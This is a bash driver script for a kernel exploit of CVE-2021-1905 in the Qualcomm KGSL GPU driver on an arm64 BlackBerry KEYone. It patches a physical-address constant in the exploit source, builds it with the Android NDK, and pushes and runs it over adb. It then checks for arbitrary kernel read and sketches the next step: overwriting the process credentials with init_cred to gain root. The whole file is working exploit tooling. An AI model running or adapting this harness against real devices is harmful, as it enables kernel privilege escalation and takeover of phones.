#!/usr/bin/env bash
# KEYone KGSL CVE-2021-1905, arm64 port -- PA fix + kernel-read run.
#
# Fix: PHYS_OFFSET is 0x40000000 on this SoC (proven by the leaked anon-page
# PTEs, e.g. lo=0x48a80fd3 -> PA ~0x48a80000), not 0x80000000. So
#   PA = VA - 0xffffffc000000000 + 0x40000000
# Expected result: [6] *selinux_enforcing=00000001 KREAD-OK
#
# Usage:  bash tools/kgsl_pa_fix_run.sh
set -u

cd "$(dirname "$0")/.." || exit 1
REPO=$(pwd)
NDK_BIN=/home/dev/cdda-bb/tc/android-ndk-r19c/toolchains/llvm/prebuilt/linux-x86_64/bin
CC="$NDK_BIN/armv7a-linux-androideabi27-clang"
SRC_IN=tools/kgsl-a64-kread2.c
SRC_OUT=tools/kgsl-a64-kread3.c
BIN=/tmp/kgsl-a64-kread3

say() { printf '%s\n' "$*"; }

[ -f "$SRC_IN" ] || { say "[-] missing $SRC_IN (build it first: python3 /tmp/mk_kread2.py tools/kgsl-a64-alias.c tools/kgsl-a64-kread2.c)"; exit 1; }
[ -x "$CC" ] || { say "[-] missing compiler: $CC"; exit 1; }
command -v adb >/dev/null || { say "[-] adb not in PATH"; exit 1; }

say "[*] patching PA constant 0x80000000 -> 0x40000000 in $SRC_IN"
python3 -I - "$SRC_IN" "$SRC_OUT" <<'PY'
import sys
src, dst = sys.argv[1], sys.argv[2]
s = open(src).read()
n = s.count('0x80000000UL') + s.count('0x80000000u')
s = s.replace('0x80000000UL', '0x40000000UL').replace('0x80000000u', '0x40000000u')
if n == 0:
    sys.exit("no 0x80000000 constants found -- refusing to guess")
open(dst, 'w').write(s)
print("replaced %d occurrence(s)" % n)
PY
[ $? -eq 0 ] || { say "[-] patch failed"; exit 1; }

say "[*] building $BIN"
"$CC" -static -O2 -w -o "$BIN" "$SRC_OUT" || { say "[-] build failed"; exit 1; }
ls -l "$BIN" || exit 1

say "[*] waiting for device"
adb wait-for-device || { say "[-] no device"; exit 1; }
adb shell 'i=0; while [ "$(getprop sys.boot_completed)" != 1 ] && [ $i -lt 60 ]; do sleep 2; i=$((i+1)); done; echo booted' || true

say "[*] rebooting for a clean KGSL state"
adb reboot || true
adb wait-for-device || { say "[-] device did not come back"; exit 1; }
adb shell 'i=0; while [ "$(getprop sys.boot_completed)" != 1 ] && [ $i -lt 60 ]; do sleep 2; i=$((i+1)); done; echo booted2' || true

say "[*] pushing and starting"
adb push "$BIN" /data/local/tmp/ >/dev/null || { say "[-] push failed"; exit 1; }
adb shell 'chmod 755 /data/local/tmp/kgsl-a64-kread3; nohup env ALIAS=1 /data/local/tmp/kgsl-a64-kread3 >/data/local/tmp/kread3.log 2>&1 & echo started' || true

sleep 18
say "[*] result:"
adb shell 'grep -E "^\[5\]|^\[6\]|^\[K\]|PARK|KREAD|RESTORED|ARMED|no empty|race failed" /data/local/tmp/kread3.log' || {
    say "[!] adb lost while reading the log; after the reboot run:"
    say "    adb shell 'cat /data/local/tmp/kread3.log'"
    exit 0
}

say ""
say "[i] KREAD-OK means arm64 kernel read works; next step is the root endgame"
say "    (init_task.tasks -> our pid 0x3c8 -> cred/real_cred 0xa00/0xab8 = init_cred)."
